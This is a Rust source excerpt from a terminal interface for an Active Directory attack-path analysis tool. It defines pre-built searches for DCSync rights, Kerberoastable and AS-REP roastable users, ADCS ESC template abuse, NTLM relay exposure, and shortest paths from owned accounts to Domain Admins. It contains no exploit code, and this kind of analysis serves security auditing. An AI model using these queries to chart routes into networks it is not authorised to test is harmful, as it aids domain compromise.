fn ui_autocomplete_kind_priority(graph: &Graph, id: NodeId) -> u8 {
    match graph.node(id).map(|node| node.kind) {
        Some(NodeKind::Domain) => 0,
        Some(NodeKind::User) => 1,
        Some(NodeKind::Computer) => 2,
        _ => 3,
    }
}

fn relationship_target_cmp(graph: &Graph, left: NodeId, right: NodeId) -> std::cmp::Ordering {
    relationship_target_priority(graph, left)
        .cmp(&relationship_target_priority(graph, right))
        .then_with(|| {
            node_display_name(graph, left)
                .to_ascii_lowercase()
                .cmp(&node_display_name(graph, right).to_ascii_lowercase())
        })
        .then_with(|| left.cmp(&right))
}

fn relationship_target_priority(graph: &Graph, id: NodeId) -> (u8, u8) {
    (
        if relationship_target_is_high_value(graph, id) {
            0
        } else {
            1
        },
        ui_autocomplete_kind_priority(graph, id),
    )
}

fn ui_node_classification_labels(graph: &Graph, id: NodeId) -> Vec<String> {
    let Some(node) = graph.node(id) else {
        return Vec::new();
    };
    let mut labels = Vec::new();
    if matches!(node.kind, NodeKind::User | NodeKind::Computer)
        && graph.node_enabled(id) == Some(true)
    {
        labels.push("Enabled".to_owned());
    }
    if node.flags.contains(NodeFlags::OWNED) {
        labels.push("Owned".to_owned());
    }
    if graph.has_effective_bitmap(id, "tier_zero") {
        labels.push("Tier Zero".to_owned());
    } else if graph.has_effective_bitmap(id, "high_value") {
        labels.push("High Value".to_owned());
    }
    if graph.is_effective_domain_controller(id) {
        labels.push("Domain Controller".to_owned());
    }
    if node.flags.contains(NodeFlags::KERBEROASTABLE) {
        labels.push("Kerberoastable".to_owned());
    }
    if node.flags.contains(NodeFlags::ASREP_ROASTABLE) {
        labels.push("AS-REP Roastable".to_owned());
    }
    if node.flags.contains(NodeFlags::LAPS) {
        labels.push("LAPS".to_owned());
    }
    if node.flags.contains(NodeFlags::ACL_PROTECTED) {
        labels.push("ACL Protected".to_owned());
    }
    if node.flags.contains(NodeFlags::DELETED) {
        labels.push("Deleted".to_owned());
    }
    labels
}

fn relationship_target_is_high_value(graph: &Graph, id: NodeId) -> bool {
    graph.has_effective_bitmap(id, "tier_zero") || graph.has_effective_bitmap(id, "high_value")
}

fn hidden_relationships_line(hidden: usize) -> String {
    if hidden == 1 {
        "... 1 similar relationship was hidden ...".to_owned()
    } else {
        format!("... {hidden} similar relationships were hidden ...")
    }
}

fn ui_resolve_selection(graph: &Graph, state: &UiState, value: &str) -> Result<NodeId> {
    let value = value.trim();
    if value.is_empty() {
        bail!("select requires a suggestion number, node id, SID, DN, or name");
    }
    if let Ok(index) = value.parse::<usize>() {
        if (1..=state.suggestions.len()).contains(&index) {
            return Ok(state.suggestions[index - 1]);
        }
        if graph.node(index as NodeId).is_some() {
            return Ok(index as NodeId);
        }
    }
    graph
        .resolve_node(value)
        .with_context(|| format!("object not found: {value}"))
}

fn ui_node_neighborhood_lines(
    graph: &Graph,
    state: &UiState,
    id: NodeId,
) -> Result<(Vec<UiSpanLine>, BTreeMap<usize, UiClickAction>)> {
    let node = graph.node(id).context("node not found")?;
    let plain = |text| UiSpanLine {
        text,
        spans: Vec::new(),
    };
    let mut lines = Vec::new();
    let mut clicks = BTreeMap::new();
    lines.push(plain(format!("Kind: {}", node.kind)));
    lines.push(plain(format!("Name: {}", graph.str(node.primary_name))));
    if let Some(object_id) = node.object_id {
        lines.push(plain(format!("Object ID: {}", graph.str(object_id))));
    }
    if let Some(sid) = node.sid {
        lines.push(plain(format!("SID: {}", graph.str(sid))));
    }
    if let Some(dn) = node.distinguished_name {
        lines.push(plain(format!("DN: {}", graph.str(dn))));
    }
    let classifications = ui_node_classification_labels(graph, id);
    lines.push(plain(format!(
        "Classifications: {}",
        if classifications.is_empty() {
            "none".to_owned()
        } else {
            classifications.join(", ")
        }
    )));
    lines.push(plain(String::new()));
    lines.push(plain("Outgoing edges:".to_owned()));
    let outgoing = graph
        .outgoing_edges(id)
        .map(|edge| edge.id)
        .collect::<Vec<_>>();
    let outgoing_start = lines.len();
    let (outgoing_lines, outgoing_clicks) = ui_edge_lines_with_expansion(graph, state, &outgoing);
    lines.extend(outgoing_lines);
    for (idx, action) in outgoing_clicks {
        let shifted = outgoing_start + idx;
        clicks.insert(shifted, ui_click_action_rebased(action, shifted));
    }
    lines.push(plain(String::new()));
    lines.push(plain("Incoming edges:".to_owned()));
    let incoming = graph
        .incoming_edges(id)
        .map(|edge| edge.id)
        .collect::<Vec<_>>();
    let incoming_start = lines.len();
    let (incoming_lines, incoming_clicks) = ui_edge_lines_with_expansion(graph, state, &incoming);
    lines.extend(incoming_lines);
    for (idx, action) in incoming_clicks {
        let shifted = incoming_start + idx;
        clicks.insert(shifted, ui_click_action_rebased(action, shifted));
    }
    if lines.len() > 300 {
        lines.truncate(300);
        clicks.retain(|idx, _| *idx < 300);
        lines.push(plain("... truncated to 300 lines".to_owned()));
    }
    Ok((lines, clicks))
}

fn ui_open_node(graph: &Graph, state: &mut UiState, id: NodeId) -> Result<()> {
    state.selected = Some(id);
    let (rows, clicks) = ui_node_neighborhood_lines(graph, state, id)?;
    let mut stats = UiStats::default();
    stats.add_node(graph, id);
    state.set_center(
        format!("Selected {}", graph.node_name(id)),
        rows.iter().map(|row| row.text.clone()).collect(),
        stats,
    );
    state.center_clicks = clicks;
    state.center_spans = rows
        .into_iter()
        .enumerate()
        .filter(|(_, row)| !row.spans.is_empty())
        .map(|(idx, row)| (idx, row.spans))
        .collect();
    state.message = format!("selected {}", graph.node_name(id));
    Ok(())
}

fn ui_apply_suggestion(graph: &Graph, state: &mut UiState, id: NodeId) -> Result<()> {
    let name = graph.node_name(id).to_owned();
    match state.focus {
        Some(UiFocus::Search) => {
            state.search = name.clone();
            state.search_cursor = ui_char_count(&state.search);
            state.suggestions = vec![id];
            ui_open_node(graph, state, id)?;
            state.focus = Some(UiFocus::Search);
        }
        Some(UiFocus::PathFrom) => {
            state.path_from = name.clone();
            state.path_from_cursor = ui_char_count(&state.path_from);
            state.selected = Some(id);
            state.selected_edge = None;
            state.right_offset = 0;
            state.suggestions = ui_search_suggestions(graph, &name, 20);
            state.focus = Some(UiFocus::PathFrom);
            state.message = format!("inserted {name} into path from");
        }
        Some(UiFocus::PathTo) => {
            state.path_to = name.clone();
            state.path_to_cursor = ui_char_count(&state.path_to);
            state.selected = Some(id);
            state.selected_edge = None;
            state.right_offset = 0;
            state.suggestions = ui_search_suggestions(graph, &name, 20);
            state.focus = Some(UiFocus::PathTo);
            state.message = format!("inserted {name} into path to");
        }
        _ => {
            ui_open_node(graph, state, id)?;
        }
    }
    Ok(())
}

fn ui_run_path(graph: &Graph, state: &mut UiState, rest: &str) -> Result<()> {
    let (from, to) = ui_parse_path(rest, state)?;
    state.path_from = from.clone();
    state.path_to = to.clone();
    let paths = run_path(graph, &from, &to, "attack", 8, 25)?;
    ui_set_center_paths(graph, state, format!("Path {from} -> {to}"), &paths)?;
    Ok(())
}

fn ui_parse_path(rest: &str, state: &UiState) -> Result<(String, String)> {
    if rest.trim().is_empty() {
        if state.path_from.is_empty() || state.path_to.is_empty() {
            bail!("path requires from/to values; use from <object> and to <object>");
        }
        return Ok((state.path_from.clone(), state.path_to.clone()));
    }
    if let Some((from, to)) = rest.split_once("->") {
        let from = from.trim();
        let to = to.trim();
        if from.is_empty() || to.is_empty() {
            bail!("path syntax is path <from> -> <to>");
        }
        return Ok((from.to_owned(), to.to_owned()));
    }
    let mut parts = rest.split_whitespace();
    let Some(from) = parts.next() else {
        bail!("path requires a source object");
    };
    let Some(to) = parts.next() else {
        bail!("path requires a target object");
    };
    Ok((from.to_owned(), to.to_owned()))
}

fn ui_run_query(graph: &Graph, state: &mut UiState, query: &str) -> Result<()> {
    ui_set_query_input(state, query);
    let trimmed = query.trim();
    if let Some(rest) = trimmed
        .strip_prefix("pb ")
        .or_else(|| trimmed.strip_prefix("prebuilt "))
    {
        ui_run_prebuilt(graph, state, &ui_unquote(rest))?;
        return Ok(());
    }
    match execute_query(graph, query)? {
        QueryResult::Nodes(ids) => ui_set_center_nodes(graph, state, "Query Nodes", &ids)?,
        QueryResult::Edges(ids) => ui_set_center_edges(graph, state, "Query Edges", &ids)?,
        QueryResult::Paths(paths) => ui_set_center_paths(graph, state, "Query Paths", &paths)?,
        QueryResult::Rows(rows) => ui_set_center_rows(state, "Query Rows", &rows),
    }
    Ok(())
}

fn ui_prebuilt_searches() -> Vec<UiPrebuiltSearch> {
    vec![
        UiPrebuiltSearch {
            title: "Map OU structure",
            description: "List custom OUs plus Users, Computers, and Domain Controllers; filter leaf types or toggle rows with ou <n>.",
            query: "pb \"Map OU structure\"",
            action: UiPrebuiltAction::MapOuStructure,
        },
        UiPrebuiltSearch {
            title: "Find Principals with DCSync Rights",
            description:
                "Find accounts with GetChanges/GetChangesAll/GetChangesInFilteredSet edges.",
            query: "edges(kind in [GetChanges, GetChangesAll, GetChangesInFilteredSet])",
            action: UiPrebuiltAction::DcsyncPrincipals,
        },
        UiPrebuiltSearch {
            title: "Users with Foreign Domain Group Membership",
            description: "Find users that belong to groups in another domain.",
            query: "pb \"Users with Foreign Domain Group Membership\"",
            action: UiPrebuiltAction::ForeignUserMembership,
        },
        UiPrebuiltSearch {
            title: "Groups with Foreign Domain Group Membership",
            description: "Find groups that belong to groups in another domain.",
            query: "pb \"Groups with Foreign Domain Group Membership\"",
            action: UiPrebuiltAction::ForeignGroupMembership,
        },
        UiPrebuiltSearch {
            title: "Map Domain Trusts",
            description: "Find SameForest, CrossForest, and TrustedBy domain trust edges.",
            query: "edges(kind in [SameForestTrust, CrossForestTrust, TrustedBy])",
            action: UiPrebuiltAction::DomainTrusts,
        },
        UiPrebuiltSearch {
            title: "Locations of Tier Zero / High Value objects",
            description: "List every object marked Tier Zero or high value.",
            query: "pb \"Locations of Tier Zero / High Value objects\"",
            action: UiPrebuiltAction::HighValueLocations,
        },
        UiPrebuiltSearch {
            title: "Shortest Paths to Unconstrained Delegation Systems",
            description: "Find attack paths to unconstrained delegation computers.",
            query: "pb \"Shortest Paths to Unconstrained Delegation Systems\"",
            action: UiPrebuiltAction::PathsToUnconstrainedDelegation,
        },
        UiPrebuiltSearch {
            title: "Shortest Paths from Kerberoastable Users",
            description: "Find shortest paths from kerberoastable users to Domain Admins.",
            query: "pb \"Shortest Paths from Kerberoastable Users\"",
            action: UiPrebuiltAction::PathsFromKerberoastableUsers,
        },
        UiPrebuiltSearch {
            title: "Shortest Path from Owned Principals",
            description: "Find paths from owned users/computers to tier-zero targets.",
            query: "pb \"Shortest Path from Owned Principals\"",
            action: UiPrebuiltAction::PathsFromOwnedPrincipals,
        },
        UiPrebuiltSearch {
            title: "Shortest Paths to Domain Admins from Owned Principals",
            description: "Find paths from owned principals to Domain Admin groups.",
            query: "pb \"Shortest Paths to Domain Admins from Owned Principals\"",
            action: UiPrebuiltAction::PathsToDomainAdminsFromOwned,
        },
        UiPrebuiltSearch {
            title: "Shortest Paths to High-Value Targets",
            description: "Find non-empty attack paths to the highest-priority reachable Tier Zero or high-value target tier for each source.",
            query: "pb \"Shortest Paths to High-Value Targets\"",
            action: UiPrebuiltAction::PathsToHighValueTargets,
        },
        UiPrebuiltSearch {
            title: "All Domain Admins",
            description: "List default admin groups and their recursive user or computer members.",
            query: "pb \"All Domain Admins\"",
            action: UiPrebuiltAction::DomainAdmins,
        },
        UiPrebuiltSearch {
            title: "Dangerous ACLs",
            description: "List ACL edges considered dangerous for attack paths.",
            query: "pb \"Dangerous ACLs\"",
            action: UiPrebuiltAction::DangerousAcls,
        },
        UiPrebuiltSearch {
            title: "Kerberoastable Users",
            description: "List enabled users with SPNs.",
            query: "nodes(kind=User, enabled=true, hasspn=true)",
            action: UiPrebuiltAction::KerberoastableUsers,
        },
        UiPrebuiltSearch {
            title: "AS-REP Roastable Users",
            description: "List enabled users that do not require pre-authentication.",
            query: "nodes(kind=User, enabled=true, dontreqpreauth=true)",
            action: UiPrebuiltAction::AsrepRoastableUsers,
        },
        UiPrebuiltSearch {
            title: "Local Admin Relationships",
            description: "List AdminTo relationships.",
            query: "edges(kind=AdminTo)",
            action: UiPrebuiltAction::LocalAdminRelationships,
        },
        UiPrebuiltSearch {
            title: "Session Relationships",
            description: "List HasSession relationships.",
            query: "edges(kind=HasSession)",
            action: UiPrebuiltAction::SessionRelationships,
        },
        UiPrebuiltSearch {
            title: "Computers where Domain Users are local administrators",
            description: "Find AdminTo rights granted to each domain's Domain Users group.",
            query: "pb \"Computers where Domain Users are local administrators\"",
            action: UiPrebuiltAction::DomainUsersExposure(UiDomainUsersExposure::LocalAdmin),
        },
        UiPrebuiltSearch {
            title: "Computers where Domain Users can read LAPS passwords",
            description: "Find LAPS read or sync rights granted to Domain Users groups.",
            query: "pb \"Computers where Domain Users can read LAPS passwords\"",
            action: UiPrebuiltAction::DomainUsersExposure(UiDomainUsersExposure::ReadLaps),
        },
        UiPrebuiltSearch {
            title: "Workstations where Domain Users can RDP",
            description: "Find non-server computers with Domain Users CanRDP rights.",
            query: "pb \"Workstations where Domain Users can RDP\"",
            action: UiPrebuiltAction::DomainUsersExposure(
                UiDomainUsersExposure::RdpWorkstations,
            ),
        },
        UiPrebuiltSearch {
            title: "Servers where Domain Users can RDP",
            description: "Find server computers with Domain Users CanRDP rights.",
            query: "pb \"Servers where Domain Users can RDP\"",
            action: UiPrebuiltAction::DomainUsersExposure(UiDomainUsersExposure::RdpServers),
        },
        UiPrebuiltSearch {
            title: "Dangerous privileges for Domain Users groups",
            description: "List attack-capable relationships originating from Domain Users groups.",
            query: "pb \"Dangerous privileges for Domain Users groups\"",
            action: UiPrebuiltAction::DomainUsersExposure(
                UiDomainUsersExposure::DangerousPrivileges,
            ),
        },
        UiPrebuiltSearch {
            title: "Paths from Domain Users to Tier Zero / High Value targets",
            description: "Find shortest attack paths from Domain Users groups to high-value targets.",
            query: "pb \"Paths from Domain Users to Tier Zero / High Value targets\"",
            action: UiPrebuiltAction::PathsFromDomainUsers,
        },
        UiPrebuiltSearch {
            title: "Domain Admins logons to non-Domain Controllers",
            description: "Find Domain Admin sessions on computers that are not domain controllers.",
            query: "pb \"Domain Admins logons to non-Domain Controllers\"",
            action: UiPrebuiltAction::DomainAdminSessionsOutsideDcs,
        },
        UiPrebuiltSearch {
            title: "Kerberoastable members of Tier Zero / High Value groups",
            description: "Find enabled Kerberoastable users in recursively privileged groups.",
            query: "pb \"Kerberoastable members of Tier Zero / High Value groups\"",
            action: UiPrebuiltAction::KerberoastableHighValue,
        },
        UiPrebuiltSearch {
            title: "Kerberoastable users with most admin privileges",
            description: "Rank Kerberoastable users by direct attack-capable relationships.",
            query: "pb \"Kerberoastable users with most admin privileges\"",
            action: UiPrebuiltAction::KerberoastableMostPrivileges,
        },
        UiPrebuiltSearch {
            title: "Shortest paths to Domain Admins",
            description: "Find shortest attack paths from users and computers to Domain Admin groups.",
            query: "pb \"Shortest paths to Domain Admins\"",
            action: UiPrebuiltAction::PathsToDomainAdmins,
        },
        UiPrebuiltSearch {
            title: "PKI hierarchy",
            description: "List certificate authorities, stores, templates, and their hierarchy edges.",
            query: "pb \"PKI hierarchy\"",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::PkiHierarchy),
        },
        UiPrebuiltSearch {
            title: "Enrollment rights on published certificate templates",
            description: "List Enroll and AutoEnroll rights on templates published by a CA.",
            query: "pb \"Enrollment rights on published certificate templates\"",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::PublishedEnrollment),
        },
        UiPrebuiltSearch {
            title: "Enrollment rights on published ESC1 certificate templates",
            description: "List enrollment rights on published ESC1-capable templates.",
            query: "pb \"Enrollment rights on published ESC1 certificate templates\"",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::Esc1Enrollment),
        },
        UiPrebuiltSearch {
            title: "Enrollment rights on published ESC2 certificate templates",
            description: "List enrollment rights on published any-purpose templates.",
            query: "pb \"Enrollment rights on published ESC2 certificate templates\"",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::Esc2Enrollment),
        },
        UiPrebuiltSearch {
            title: "Enrollment rights on published enrollment agent certificate templates",
            description: "List enrollment rights on published certificate-request-agent templates.",
            query: "pb \"Enrollment rights on published enrollment agent certificate templates\"",
            action: UiPrebuiltAction::Certificate(
                UiCertificateSearch::EnrollmentAgentEnrollment,
            ),
        },
        UiPrebuiltSearch {
            title: "Enrollment rights on published certificate templates with no security extension",
            description: "List enrollment rights on published ESC9-style templates.",
            query: "pb \"Enrollment rights on published certificate templates with no security extension\"",
            action: UiPrebuiltAction::Certificate(
                UiCertificateSearch::NoSecurityExtensionEnrollment,
            ),
        },
        UiPrebuiltSearch {
            title: "Enrollment rights on templates published to CAs with user-specified SAN",
            description: "List enrollment rights where the publishing CA permits user-specified SAN.",
            query: "pb \"Enrollment rights on templates published to CAs with user-specified SAN\"",
            action: UiPrebuiltAction::Certificate(
                UiCertificateSearch::UserSpecifiedSanEnrollment,
            ),
        },
        UiPrebuiltSearch {
            title: "CA administrators and CA managers",
            description: "List principals with ManageCA or ManageCertificates rights.",
            query: "edges(kind in [ManageCA, ManageCertificates])",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::CaManagers),
        },
        UiPrebuiltSearch {
            title: "Domain controllers with weak certificate binding enabled",
            description: "Find DCs whose strong certificate binding enforcement is disabled or compatible.",
            query: "pb \"Domain controllers with weak certificate binding enabled\"",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::DcWeakBinding),
        },
        UiPrebuiltSearch {
            title: "Domain controllers with UPN certificate mapping enabled",
            description: "Find DCs that permit weak UPN certificate mapping.",
            query: "pb \"Domain controllers with UPN certificate mapping enabled\"",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::DcUpnMapping),
        },
        UiPrebuiltSearch {
            title: "Non-default permissions on Issuance Policy objects",
            description: "List dangerous non-default ACLs targeting issuance-policy objects.",
            query: "pb \"Non-default permissions on Issuance Policy objects\"",
            action: UiPrebuiltAction::Certificate(
                UiCertificateSearch::IssuancePolicyPermissions,
            ),
        },
        UiPrebuiltSearch {
            title: "Enrollment rights on certificate templates with OIDGroupLink",
            description: "List enrollment rights on templates linked to a group through issuance policy.",
            query: "pb \"Enrollment rights on certificate templates with OIDGroupLink\"",
            action: UiPrebuiltAction::Certificate(UiCertificateSearch::OidGroupLinkEnrollment),
        },
        UiPrebuiltSearch {
            title: "Enabled Tier Zero / High Value principals inactive for 60 days",
            description: "Find enabled privileged users and computers inactive for at least 60 days.",
            query: "pb \"Enabled Tier Zero / High Value principals inactive for 60 days\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::InactiveHighValue),
        },
        UiPrebuiltSearch {
            title: "Tier Zero / High Value users not requiring smart card authentication",
            description: "Find privileged enabled users without SmartcardRequired.",
            query: "pb \"Tier Zero / High Value users not requiring smart card authentication\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::HighValueNoSmartCard),
        },
        UiPrebuiltSearch {
            title: "Domains where unprivileged users can join computers",
            description: "Find domains whose MachineAccountQuota is greater than zero.",
            query: "pb \"Domains where unprivileged users can join computers\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::MachineAccountQuota),
        },
        UiPrebuiltSearch {
            title: "Domains where smart card account passwords do not expire",
            description: "Find domains that exempt smart-card-only accounts from password expiry.",
            query: "pb \"Domains where smart card account passwords do not expire\"",
            action: UiPrebuiltAction::Hygiene(
                UiHygieneSearch::SmartCardPasswordNeverExpires,
            ),
        },
        UiPrebuiltSearch {
            title: "Abusable cross-forest trusts",
            description: "Find cross-forest trusts lacking selective authentication or SID filtering.",
            query: "pb \"Abusable cross-forest trusts\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::AbusableCrossForestTrusts),
        },
        UiPrebuiltSearch {
            title: "Computers with unsupported operating systems",
            description: "Find enabled computers running end-of-support Windows releases.",
            query: "pb \"Computers with unsupported operating systems\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::UnsupportedOperatingSystems),
        },
        UiPrebuiltSearch {
            title: "Users which do not require a password to authenticate",
            description: "Find enabled users with PasswordNotReqd.",
            query: "pb \"Users which do not require a password to authenticate\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::PasswordNotRequired),
        },
        UiPrebuiltSearch {
            title: "Users with passwords not rotated in over 1 year",
            description: "Find enabled users whose password was last set over one year ago.",
            query: "pb \"Users with passwords not rotated in over 1 year\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::PasswordOlderThanOneYear),
        },
        UiPrebuiltSearch {
            title: "Nested groups within Tier Zero / High Value",
            description: "List group-to-group membership edges beneath privileged groups.",
            query: "pb \"Nested groups within Tier Zero / High Value\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::NestedHighValueGroups),
        },
        UiPrebuiltSearch {
            title: "Disabled Tier Zero / High Value principals",
            description: "Find disabled users and computers that retain privileged placement.",
            query: "pb \"Disabled Tier Zero / High Value principals\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::DisabledHighValue),
        },
        UiPrebuiltSearch {
            title: "Principals with passwords stored using reversible encryption",
            description: "Find users and computers with reversible password encryption enabled.",
            query: "pb \"Principals with passwords stored using reversible encryption\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::ReversibleEncryption),
        },
        UiPrebuiltSearch {
            title: "Principals with DES-only Kerberos authentication",
            description: "Find users and computers restricted to DES Kerberos encryption.",
            query: "pb \"Principals with DES-only Kerberos authentication\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::DesOnly),
        },
        UiPrebuiltSearch {
            title: "Principals with weak supported Kerberos encryption types",
            description: "Find principals supporting DES or RC4 encryption.",
            query: "pb \"Principals with weak supported Kerberos encryption types\"",
            action: UiPrebuiltAction::Hygiene(UiHygieneSearch::WeakKerberosEncryption),
        },
        UiPrebuiltSearch {
            title: "Tier Zero / High Value users with non-expiring passwords",
            description: "Find privileged users with PasswordNeverExpires.",
            query: "pb \"Tier Zero / High Value users with non-expiring passwords\"",
            action: UiPrebuiltAction::Hygiene(
                UiHygieneSearch::HighValuePasswordNeverExpires,
            ),
        },
        UiPrebuiltSearch {
            title: "All coercion and NTLM relay edges",
            description: "List every collected coercion or NTLM-relay relationship.",
            query: "pb \"All coercion and NTLM relay edges\"",
            action: UiPrebuiltAction::Ntlm(UiNtlmSearch::CoerceAndRelayEdges),
        },
        UiPrebuiltSearch {
            title: "ESC8-vulnerable Enterprise CAs",
            description: "Find Enterprise CAs exposing vulnerable web enrollment.",
            query: "pb \"ESC8-vulnerable Enterprise CAs\"",
            action: UiPrebuiltAction::Ntlm(UiNtlmSearch::Esc8EnterpriseCas),
        },
        UiPrebuiltSearch {
            title: "Computers with membership in Protected Users",
            description: "Find computer accounts recursively belonging to Protected Users.",
            query: "pb \"Computers with membership in Protected Users\"",
            action: UiPrebuiltAction::Ntlm(UiNtlmSearch::ProtectedUsersComputers),
        },
        UiPrebuiltSearch {
            title: "Domain controllers vulnerable to NTLM relay to LDAP",
            description: "Find DCs without LDAP signing or channel binding enforcement.",
            query: "pb \"Domain controllers vulnerable to NTLM relay to LDAP\"",
            action: UiPrebuiltAction::Ntlm(UiNtlmSearch::DcsRelayToLdap),
        },
        UiPrebuiltSearch {
            title: "Computers with the WebClient running",
            description: "Find computers where the WebClient service was observed running.",
            query: "pb \"Computers with the WebClient running\"",
            action: UiPrebuiltAction::Ntlm(UiNtlmSearch::WebClientRunning),
        },
        UiPrebuiltSearch {
            title: "Computers not requiring inbound SMB signing",
            description: "Find computers that permit unsigned inbound SMB sessions.",
            query: "pb \"Computers not requiring inbound SMB signing\"",
            action: UiPrebuiltAction::Ntlm(UiNtlmSearch::InboundSmbSigningNotRequired),
        },
        UiPrebuiltSearch {
            title: "Certificate ESC Findings",
            description: "List AD CS certificate abuse findings.",
            query: "pb \"Certificate ESC Findings\"",
            action: UiPrebuiltAction::CertificateEsc,
        },
    ]
}

fn ui_run_prebuilt(graph: &Graph, state: &mut UiState, value: &str) -> Result<()> {
    let searches = ui_prebuilt_searches();
    if value.trim().is_empty() {
        let mut lines = Vec::new();
        for section in UiPrebuiltSection::ALL {
            if !lines.is_empty() {
                lines.push(String::new());
            }
            lines.push(section.title().to_owned());
            for search in searches
                .iter()
                .filter(|search| search.action.section() == section)
            {
                lines.push(search.title.to_owned());
                lines.push(format!("  {}", search.description));
            }
        }
        state.set_center("Pre-built Searches", lines, UiStats::default());
        return Ok(());
    }

    let search = if let Ok(index) = value.parse::<usize>() {
        searches.get(index.saturating_sub(1)).copied()
    } else {
        let value = value.to_ascii_lowercase();
        searches
            .iter()
            .copied()
            .find(|search| search.title.to_ascii_lowercase().contains(&value))
    }
    .with_context(|| format!("pre-built search not found: {value}"))?;

    ui_run_prebuilt_action(graph, state, search)
}

fn ui_run_prebuilt_action(
    graph: &Graph,
    state: &mut UiState,
    search: UiPrebuiltSearch,
) -> Result<()> {
    ui_set_query_input(state, search.query);
    if !search.query.starts_with("pb ") {
        match execute_query(graph, search.query)? {
            QueryResult::Nodes(ids) => ui_set_center_nodes(graph, state, search.title, &ids)?,
            QueryResult::Edges(ids) => ui_set_center_edges(graph, state, search.title, &ids)?,
            QueryResult::Paths(paths) => ui_set_center_paths(graph, state, search.title, &paths)?,
            QueryResult::Rows(rows) => ui_set_center_rows(state, search.title, &rows),
        }
        return Ok(());
    }
    match search.action {
        UiPrebuiltAction::MapOuStructure => ui_map_ou_structure(graph, state),
        UiPrebuiltAction::HighValueLocations => {
            let ids = ui_high_value_target_nodes(graph);
            ui_set_center_nodes(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::DcsyncPrincipals => {
            let ids = graph
                .edges
                .iter()
                .filter(|edge| {
                    matches!(
                        edge.kind,
                        EdgeKind::GetChanges
                            | EdgeKind::GetChangesAll
                            | EdgeKind::GetChangesInFilteredSet
                    )
                })
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::ForeignUserMembership => {
            let ids = ui_foreign_membership_edges(graph, NodeKind::User);
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::ForeignGroupMembership => {
            let ids = ui_foreign_membership_edges(graph, NodeKind::Group);
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::DomainTrusts => {
            let ids = graph
                .edges
                .iter()
                .filter(|edge| {
                    matches!(
                        edge.kind,
                        EdgeKind::SameForestTrust
                            | EdgeKind::CrossForestTrust
                            | EdgeKind::TrustedBy
                    )
                })
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::PathsToUnconstrainedDelegation => {
            let targets = graph
                .nodes
                .iter()
                .filter(|node| node.kind == NodeKind::Computer)
                .filter(|node| {
                    blood_bool_prop(
                        graph,
                        node.id,
                        &["unconstraineddelegation", "trustedfordelegation"],
                    )
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            let starts = ui_default_path_starts(graph);
            ui_set_shortest_paths(graph, state, search.title, starts, targets)?;
        }
        UiPrebuiltAction::PathsFromKerberoastableUsers => {
            let starts = graph
                .nodes
                .iter()
                .filter(|node| {
                    node.kind == NodeKind::User
                        && graph.node_enabled(node.id) == Some(true)
                        && node.flags.contains(NodeFlags::KERBEROASTABLE)
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            let targets = blood_domain_admin_groups(graph)
                .into_iter()
                .collect::<Vec<_>>();
            ui_set_shortest_paths(graph, state, search.title, starts, targets)?;
        }
        UiPrebuiltAction::PathsFromOwnedPrincipals => {
            let starts = ui_owned_path_starts(graph, state);
            ui_set_prioritized_tier_zero_paths(graph, state, search.title, starts)?;
        }
        UiPrebuiltAction::PathsToDomainAdminsFromOwned => {
            let starts = ui_owned_path_starts(graph, state);
            let targets = blood_domain_admin_groups(graph)
                .into_iter()
                .collect::<Vec<_>>();
            ui_set_shortest_paths(graph, state, search.title, starts, targets)?;
        }
        UiPrebuiltAction::PathsToHighValueTargets => {
            let starts = ui_non_high_value_path_starts(
                ui_default_path_starts(graph),
                &ui_tier_zero_target_priorities(graph),
            );
            ui_set_prioritized_tier_zero_paths(graph, state, search.title, starts)?;
        }
        UiPrebuiltAction::DomainAdmins => ui_set_domain_admins(graph, state, search.title)?,
        UiPrebuiltAction::DangerousAcls => {
            let ids = graph
                .edges
                .iter()
                .filter(|edge| is_acl_edge(edge.kind))
                .filter(|edge| !blood_is_default_admin_principal(graph, edge.src))
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::KerberoastableUsers => {
            let ids = graph
                .nodes
                .iter()
                .filter(|node| {
                    node.kind == NodeKind::User
                        && graph.node_enabled(node.id) == Some(true)
                        && node.flags.contains(NodeFlags::KERBEROASTABLE)
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::AsrepRoastableUsers => {
            let ids = graph
                .nodes
                .iter()
                .filter(|node| {
                    node.kind == NodeKind::User
                        && graph.node_enabled(node.id) == Some(true)
                        && node.flags.contains(NodeFlags::ASREP_ROASTABLE)
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::LocalAdminRelationships => {
            let ids = graph
                .edges
                .iter()
                .filter(|edge| edge.kind == EdgeKind::AdminTo)
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::SessionRelationships => {
            let ids = graph
                .edges
                .iter()
